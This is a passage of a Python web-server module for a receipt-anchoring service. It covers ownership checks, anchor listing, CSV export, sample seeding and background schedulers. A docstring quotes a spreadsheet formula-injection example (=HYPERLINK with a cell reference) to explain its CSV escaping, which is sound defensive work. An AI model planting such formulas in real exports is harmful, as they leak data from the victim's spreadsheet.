    if rec.get("private"):
        return bool(account_id) and rec.get("owner_id") == account_id
    source = rec.get("source")
    if source in sources:
        return True
    if isinstance(source, str) and source.startswith("api:"):
        owner = api_keys.prefix_owner(issuers.get(source[4:], []), rec.get("created_at"))
        return owner is not None and owner == email.lower()
    return False


def _count_anchors_for_email(email: str) -> int:
    """Fast O(receipts) count of anchors owned by this email.

    Uses the same ownership predicate as exports and privacy changes, with
    the historical key lookup precomputed once for the entire scan.
    """
    if not email:
        return 0
    ownership = _receipt_ownership_context(email)
    receipts_dir = engine.RECEIPTS_DIR
    if not receipts_dir.exists():
        return 0
    count = 0
    for child in receipts_dir.iterdir():
        if not child.is_dir():
            continue
        rfile = child / "receipt.json"
        if not rfile.exists():
            continue
        try:
            rec = json.loads(rfile.read_text())
        except (OSError, json.JSONDecodeError):
            continue
        if _receipt_belongs_to(rec, email, context=ownership):
            count += 1
    return count


_WEEKLY_CACHE: dict = {"ts": 0.0, "rows": []}


def _list_weekly_anchors(limit: int = 16) -> list[dict]:
    """The latest weekly anchors the office itself made, 300s cache.

    The office re-anchors its own foundations on a schedule
    (scripts/weekly_anchor.py); this powers the public /standing-record page.
    A "weekly-" label is not enough: anyone can choose a label. Which rows
    qualify, and why, is in server/standing_record.py.
    """
    import time as _time
    now = _time.time()
    if now - _WEEKLY_CACHE["ts"] < 300:
        return _WEEKLY_CACHE["rows"]

    def _weekly_receipts():
        receipts_dir = engine.RECEIPTS_DIR
        if not receipts_dir.exists():
            return
        for child in receipts_dir.iterdir():
            if not child.is_dir():
                continue
            rfile = child / "receipt.json"
            if not rfile.exists():
                continue
            try:
                rec = json.loads(rfile.read_text())
            except (OSError, json.JSONDecodeError):
                continue
            if isinstance(rec, dict) and str(rec.get("client_label") or "").startswith("weekly-"):
                yield rec

    office_rows = standing_record.listed(_weekly_receipts(), limit) if standing_record else []
    rows = [{
        "receipt_id": rec.get("receipt_id"),
        "client_label": rec.get("client_label"),
        "created_at": rec.get("created_at"),
        "btc_pinned_at": rec.get("btc_pinned_at"),
    } for rec in office_rows]
    _WEEKLY_CACHE.update(ts=now, rows=rows)
    return _WEEKLY_CACHE["rows"]


def _list_anchors_for_email(
    email: str,
    limit: int = 50,
    before: str | None = None,
    with_more_flag: bool = False,
    hash_prefix: str | None = None,
    label_substr: str | None = None,
    private_only: bool | None = None,
):
    """Return the most recent anchors anchored under this email's subscription.

    Pack purchases are not joined here — Pack receipts go via email at anchor
    time, so the dashboard scope is subscriber-only.

    Cursor pagination: pass `before=<created_at>` to fetch the page strictly
    older than that timestamp. When `with_more_flag=True`, returns
    (rows, has_more) instead of just rows.

    Vault filters (receipt vault feature):
      - hash_prefix: case-insensitive hex prefix match on hash_hex
      - label_substr: case-insensitive substring match on client_label
      - private_only: if True, only private receipts; if False, only public;
                      if None, both.
    """
    if not email:
        return ([], False) if with_more_flag else []
    # Resolve legacy key-prefix ambiguity once for this entire listing.
    ownership = _receipt_ownership_context(email)
    receipts_dir = engine.RECEIPTS_DIR
    if not receipts_dir.exists():
        return ([], False) if with_more_flag else []
    rows: list[dict] = []
    # Normalize filters once
    norm_prefix = (hash_prefix or "").strip().lower()
    norm_label = (label_substr or "").strip().lower()
    for child in receipts_dir.iterdir():
        if not child.is_dir():
            continue
        rfile = child / "receipt.json"
        if not rfile.exists():
            continue
        try:
            rec = json.loads(rfile.read_text())
        except (OSError, json.JSONDecodeError):
            continue
        if not _receipt_belongs_to(rec, email, context=ownership):
            continue
        created = rec.get("created_at", "")
        if before is not None and created >= before:
            continue
        # Vault filters
        if norm_prefix and not (rec.get("hash_hex", "") or "").startswith(norm_prefix):
            continue
        if norm_label:
            lbl = (rec.get("client_label") or "").lower()
            if norm_label not in lbl:
                continue
        if private_only is True and not rec.get("private"):
            continue
        if private_only is False and rec.get("private"):
            continue
        rows.append({
            "receipt_id": rec.get("receipt_id"),
            "created_at": created,
            "client_label": rec.get("client_label"),
            "hash_hex": rec.get("hash_hex"),
            "sha512_hex": rec.get("sha512_hex"),
            "private": bool(rec.get("private", False)),
            "calendars_ok": rec.get("calendars_ok"),
            "calendars_total": rec.get("calendars_total"),
            # Map-based on purpose: a vault page lists many receipts and the
            # proof-first path would read five .ots files per row. The anchor
            # and verify surfaces, which already hold the bytes, read the
            # proofs themselves.
            "calendars_distinct_ok": engine.distinct_calendars(rec.get("successes")),
            "calendars_distinct_total": engine.CALENDARS_DISTINCT_TOTAL,
            "status": rec.get("status", "pending"),
            "btc_pinned_at": rec.get("btc_pinned_at"),
        })
    rows.sort(key=lambda r: r.get("created_at", ""), reverse=True)
    page = rows[:limit]
    if with_more_flag:
        return page, len(rows) > limit
    return page


def _anchors_to_csv(anchors: list[dict]) -> str:
    """RFC 4180 CSV of anchor records. Header row included.

    Columns are the ones every B2B procurement workflow asks for:
    when, what (label + hash), where on the chain (status + pinned),
    redundancy (calendars).
    """
    buf = io.StringIO()
    fields = [
        "created_at_utc",
        "receipt_id",
        "client_label",
        "sha256",
        "sha512",
        "calendars_ok",
        "calendars_total",
        "status",
        "btc_pinned_at",
    ]
    writer = csv.writer(buf, lineterminator="\r\n")
    writer.writerow(fields)
    for a in anchors:
        writer.writerow([
            a.get("created_at", ""),
            # Ids are url-safe base64: about 1 in 64 begins with '-', which a
            # spreadsheet reads as a formula (#NAME?).
            _csv_text(a.get("receipt_id", "")),
            _csv_text(a.get("client_label") or ""),
            a.get("hash_hex", ""),
            a.get("sha512_hex") or "",
            a.get("calendars_ok", ""),
            a.get("calendars_total", ""),
            a.get("status", ""),
            a.get("btc_pinned_at") or "",
        ])
    return buf.getvalue()


def _csv_text(value) -> str:
    """A free-text cell a spreadsheet will show as text, never evaluate.

    A label is whatever the anchoring client sent (up to 200 chars), and
    integrations build labels from file names and commit messages. A cell
    that starts with = + - @ or a tab/CR is a formula in Excel and Sheets,
    e.g. =HYPERLINK("http://…/?"&A2) exfiltrates a neighbouring cell when the
    owner opens the export. A leading apostrophe makes it literal text."""
    text = str(value)
    return "'" + text if text[:1] in ("=", "+", "-", "@", "\t", "\r") else text


def _seed_sample_receipt() -> None:
    """Copy web/sample/ → <RECEIPTS_DIR>/<sample_id>/ on first boot if missing.

    Keeps the canonical sample in one place (web/sample/, in git) while
    making /api/verify/<sample_id> work in prod without git-tracking
    the receipts/ dir. Targets engine.RECEIPTS_DIR which is env-configurable
    so prod points at the mounted volume.
    """
    sample_meta = WEB_DIR / "sample" / "index.json"
    if not sample_meta.exists():
        return
    import shutil
    try:
        meta = json.loads(sample_meta.read_text())
    except (OSError, json.JSONDecodeError):
        return
    rid = meta.get("receipt_id")
    if not rid:
        return
    target = engine.RECEIPTS_DIR / rid
    if target.exists():
        return
    target.parent.mkdir(parents=True, exist_ok=True)
    sample_dir = WEB_DIR / "sample"
    # `target.exists()` above is a fast path, NOT the decision. Two server
    # processes booting against one ORPHO_DATA_DIR (an overlapping deploy, or a
    # second machine on a shared volume) both pass that check and then race
    # here — the loser used to die with FileExistsError BEFORE binding its
    # port, i.e. a crash-on-boot, not a warning. mkdir is atomic, so let it BE
    # the claim: whoever creates the directory seeds it, everyone else returns.
    try:
        target.mkdir()
    except FileExistsError:
        return
    for item in sample_dir.iterdir():
        if item.name in ("index.json",):
            continue
        shutil.copy2(item, target / item.name, follow_symlinks=False)
    sys.stderr.write(f"seeded sample receipt {rid} from {sample_dir} → {target}\n")


def _seed_sample_folder_receipt() -> None:
    """Copy web/sample-folder/ → <RECEIPTS_DIR>/<id>/ on first boot if missing.

    The folder analogue of _seed_sample_receipt: a permanent, git-tracked
    dataset-provenance certificate sample (receipt.json + manifest.json + the
    .ots proofs) so /certificate/<id> has a live demo that never prunes. The
    seeded receipt sets paths_public so the manifest renders in full publicly.
    """
    sample_meta = WEB_DIR / "sample-folder" / "index.json"
    if not sample_meta.exists():
        return
    import shutil
    try:
        meta = json.loads(sample_meta.read_text())
    except (OSError, json.JSONDecodeError):
        return
    rid = meta.get("receipt_id")
    if not rid:
        return
    target = engine.RECEIPTS_DIR / rid
    if target.exists():
        return
    target.parent.mkdir(parents=True, exist_ok=True)
    sample_dir = WEB_DIR / "sample-folder"
    # Same boot race as _seed_sample_receipt — mkdir is the atomic claim.
    try:
        target.mkdir()
    except FileExistsError:
        return
    for item in sample_dir.iterdir():
        if item.name in ("index.json",):
            continue
        shutil.copy2(item, target / item.name, follow_symlinks=False)
    sys.stderr.write(f"seeded sample folder receipt {rid} from {sample_dir} → {target}\n")


def _start_stats_warmup() -> None:
    """Run the /api/stats ledger scan once in the background at boot.

    @stats-cold-start, measured in production 2026-11-16: the first /api/stats
    on a fresh process took 10.769 s, all in the ledger scan (423 rows; a
    per-receipt manifest probe on a cold volume, remembered afterwards). The
    post-deploy route check arrives ~100 s after boot with a 10 s timeout and
    was always that first caller. Paying the scan here keeps it off every
    request path. ORPHO_STATS_WARMUP=0 turns it off.
    """
    if os.environ.get("ORPHO_STATS_WARMUP", "1") != "1":
        return

    def warm() -> None:
        t0 = time.monotonic()
        try:
            # Warm only the per-receipt manifest memo (the slow part). Calling
            # stats.snapshot() here would also fill the 60 s response cache
            # with boot-time counts, so the first real reader could see a
            # stale count (caught by test_openapi_contract on PR #315).
            rows = stats.warm_ledger_memo()
            sys.stderr.write(f"[stats] warmed in {time.monotonic() - t0:.3f}s (rows {rows})\n")
        except Exception as exc:  # noqa: BLE001 — a warm-up failure must not stop the server
            sys.stderr.write(f"[stats] warm-up failed: {type(exc).__name__}\n")

    threading.Thread(target=warm, name="stats-warmup", daemon=True).start()


def _start_upgrade_scheduler() -> None:
    """Background thread that runs upgrade_worker on a cadence.

    Without this the OTS calendars never get re-polled, so receipts stay
    in 'pending' status indefinitely even after Bitcoin pinning happens.

    Cadence: first run 60s after startup (give the server time to come up),
    then every hour.

    Concurrency note: `fcntl.flock` in upgrade_worker / file_lock is host-
    local — on Fly each machine has its own filesystem, so the lock does
    NOT prevent two VMs from running the worker simultaneously. The worker
    is idempotent so concurrent runs won't corrupt state, but they would
    triple our outbound OTS-calendar traffic at higher VM counts.

    Leader-election today is opt-in via the ORPHO_UPGRADE_LEADER env var:
    set it to "1" on exactly one Fly machine (or one local process). On
    every other machine the scheduler is a no-op. The default is "1" so
    the single-VM case works without extra config. When you scale past
    one machine, set ORPHO_UPGRADE_LEADER=0 on all but one.
    """
    is_leader = os.environ.get("ORPHO_UPGRADE_LEADER", "1") == "1"
    if not is_leader:
        sys.stderr.write("[upgrade] disabled on this machine (ORPHO_UPGRADE_LEADER != 1)\n")
        return
    import threading
    import upgrade_worker
    interval = int(os.environ.get("ORPHO_UPGRADE_INTERVAL_SEC", "3600"))
    initial_delay = int(os.environ.get("ORPHO_UPGRADE_INITIAL_DELAY_SEC", "60"))

    def loop() -> None:
        time.sleep(initial_delay)
        while True:
            try:
                summary = upgrade_worker.upgrade_all()
                sys.stderr.write(
                    f"[upgrade] scanned={summary['scanned']} upgraded={summary['upgraded']} "
                    f"skipped={summary['skipped']} lock_open_failed={summary.get('lock_open_failed', 0)}\n"
                )
            except Exception as exc:  # noqa: BLE001 — worker errors must not kill the thread
                sys.stderr.write(f"[upgrade] error: {type(exc).__name__}: {exc}\n")
            time.sleep(interval)

    t = threading.Thread(target=loop, name="upgrade-worker", daemon=True)
    t.start()


def _start_cadence_scheduler() -> None:
    """Background thread that fires approved cold-outreach cadence runs.

    Default-off by design. Set ORPHO_CADENCE_AUTOMATION_ENABLED=1 after
    founder approval; otherwise the thread logs a disabled line and never
    invokes the runner. When enabled, it wakes once an hour, and when the
    current UTC time matches (hour == 14, weekday in {Tue=1, Wed=2, Thu=3})
    it invokes scripts/cadence_runner.py --execute.

    Idempotency: a state file at DATA_DIR/.cadence_last_run records the iso date
    of the last successful fire. The scheduler refuses to fire twice on the same
    UTC date even if clock drift / restart causes the hour-14 window to be
    observed more than once.

    Kill switch: set ORPHO_CADENCE_DISABLED=1 (e.g. via `fly secrets set`) and
    the loop becomes a no-op at the next wake. No restart required. The runner
    enforces the same switch and the same opt-in env before sending.

    The cadence_runner itself enforces the 20/day hard cap and the Tue-Thu
    day-of-week gate, so this scheduler is a thin wall-clock trigger.
    """
    import threading
    import subprocess
    from datetime import datetime, timezone

    state_path = DATA_DIR / ".cadence_last_run"
    runner_path = ROOT / "scripts" / "cadence_runner.py"

    def _parse_sent_ok(stdout: str) -> str:
        # cadence_runner prints "done · sent_ok=K failed=F dry=D" on its last line
        for token in stdout.split():
            if token.startswith("sent_ok="):
                return token.split("=", 1)[1]
        return "?"

    def loop() -> None:
        while True:
            try:
                if os.environ.get("ORPHO_CADENCE_DISABLED", "") == "1":
                    sys.stderr.write("[cadence] disabled via ORPHO_CADENCE_DISABLED=1\n")
                elif os.environ.get("ORPHO_CADENCE_AUTOMATION_ENABLED", "") != "1":
                    sys.stderr.write(
                        "[cadence] automation not enabled "
                        "(set ORPHO_CADENCE_AUTOMATION_ENABLED=1 to allow approved runs)\n"
                    )
                else:
                    now = datetime.now(timezone.utc)
                    hour = now.hour
                    weekday = now.weekday()  # Mon=0, Tue=1, Wed=2, Thu=3
                    today_iso = now.date().isoformat()
                    if hour == 14 and weekday in (1, 2, 3):
                        last_run = ""
                        if state_path.exists():
                            try:
                                last_run = state_path.read_text().strip()
                            except Exception:  # noqa: BLE001
                                last_run = ""
                        if last_run == today_iso:
                            sys.stderr.write(
                                f"[cadence] already fired today ({today_iso}); skipping\n"
                            )
                        else:
                            proc = subprocess.run(
                                ["python3", str(runner_path), "--execute"],
                                capture_output=True,
                                text=True,
                                timeout=600,
                            )
                            sent_ok = _parse_sent_ok(proc.stdout or "")
                            sys.stderr.write(
                                f"[cadence] hour={hour} weekday={weekday} "
                                f"returncode={proc.returncode} sent_ok={sent_ok}\n"
                            )
                            if proc.returncode == 0:
                                try:
                                    state_path.parent.mkdir(parents=True, exist_ok=True)
                                    state_path.write_text(today_iso)
                                except Exception as exc:  # noqa: BLE001
                                    sys.stderr.write(
                                        f"[cadence] state write error: "
                                        f"{type(exc).__name__}: {exc}\n"
                                    )
            except Exception as exc:  # noqa: BLE001 — scheduler errors must not kill the thread
                sys.stderr.write(f"[cadence] error: {type(exc).__name__}: {exc}\n")
            time.sleep(3600)

    t = threading.Thread(target=loop, name="cadence-scheduler", daemon=True)
    t.start()


def _start_funnel_digest_scheduler() -> None:
    """Background thread that emails the weekly funnel digest each Monday at 14:00 UTC.

    Wakes once an hour; when the current UTC time matches (hour == 14,
    weekday == 0 = Monday) it invokes scripts/funnel_digest.py. The
    underlying script enforces its own same-day idempotency guard via
    DATA_DIR/.funnel_digest_last_run, so a re-fire within the hour-14
    window is a no-op.

    Kill switch: set ORPHO_FUNNEL_DIGEST_DISABLED=1 (e.g. via `fly
    secrets set`) and the loop becomes a no-op at the next wake. The
    thread keeps running so the switch can be cleared without a restart.

    No yes/no founder click required — this is operational mail.
    """
    import threading
    import subprocess
    from datetime import datetime, timezone

    runner_path = ROOT / "scripts" / "funnel_digest.py"

    def loop() -> None:
        while True:
            try:
                if os.environ.get("ORPHO_FUNNEL_DIGEST_DISABLED", "") == "1":
                    sys.stderr.write(
                        "[funnel-digest] disabled via ORPHO_FUNNEL_DIGEST_DISABLED=1\n"
                    )
                else:
                    now = datetime.now(timezone.utc)
                    hour = now.hour
                    weekday = now.weekday()  # Mon=0 .. Sun=6
                    if hour == 14 and weekday == 0:
                        proc = subprocess.run(
                            ["python3", str(runner_path)],
                            capture_output=True,
                            text=True,
                            timeout=300,
                        )
                        sys.stderr.write(
                            f"[funnel-digest] hour={hour} weekday={weekday} "
                            f"returncode={proc.returncode}\n"
                        )
            except Exception as exc:  # noqa: BLE001 — scheduler errors must not kill the thread
                sys.stderr.write(
                    f"[funnel-digest] error: {type(exc).__name__}: {exc}\n"
                )
            time.sleep(3600)

    t = threading.Thread(target=loop, name="funnel-digest", daemon=True)
    t.start()


def main() -> int:
    WEB_DIR.mkdir(parents=True, exist_ok=True)
    _seed_sample_receipt()
    _seed_sample_folder_receipt()
    _start_upgrade_scheduler()
    _start_cadence_scheduler()
    _start_funnel_digest_scheduler()
    _start_stats_warmup()
    # A pay-to address with an asset whose EIP-712 domain is unknown leaves the
    # rail unarmed (no facilitator could verify it); say so, or the founder sees
    # only `x402.armed: false` in /api/health with no reason.
    if os.environ.get("ORPHO_X402_PAY_TO_ADDRESS", "").strip() and x402.asset_domain() is None:
        sys.stderr.write("[x402] NOT ARMED: ORPHO_X402_ASSET has no known EIP-712 domain; "
                         "set ORPHO_X402_ASSET_NAME and ORPHO_X402_ASSET_VERSION\n")
    # No anchor is in flight yet, so an x402 claim standing with no delivery
    # row is a payment a crash stranded; release it so its payload can redeem.
    try:
        stranded = x402.release_stranded_claims()
        if stranded:
            sys.stderr.write(f"[x402] released {stranded} stranded claim(s) at boot\n")
    except x402.ClaimSetUnavailable as e:
        sys.stderr.write(f"[x402] could not reconcile claims at boot: {e}\n")
    # Settled payments whose Stripe booking failed (or was cut off by a crash)
    # are re-sent with their original Idempotency-Key. Off the boot path: a
    # slow Stripe must not hold the port closed.
    try:
        stripe_pending = x402.stripe_pending_count() if x402.stripe_record_enabled() else 0
    except OSError as e:
        stripe_pending = 0
        sys.stderr.write(f"[x402] stripe pending file unreadable at boot ({type(e).__name__})\n")
    if stripe_pending:
        def _retry_stripe_pending() -> None:
            try:
                done, left = x402.retry_stripe_pending()
                sys.stderr.write(f"[x402] stripe pending at boot: {done} recorded, "
                                 f"{left} still pending\n")
            except Exception as e:
                sys.stderr.write(f"[x402] stripe pending retry failed ({type(e).__name__})\n")
        threading.Thread(target=_retry_stripe_pending, name="x402-stripe-retry",
                         daemon=True).start()
    server = ThreadingHTTPServer((HOST, PORT), Handler)
    # The port actually bound (PORT=0 lets the OS choose, as the test harness
    # does); for any fixed PORT this is the same number.
    sys.stderr.write(f"orphograph listening on http://{HOST}:{server.server_address[1]}\n")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        sys.stderr.write("\nshutting down\n")
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
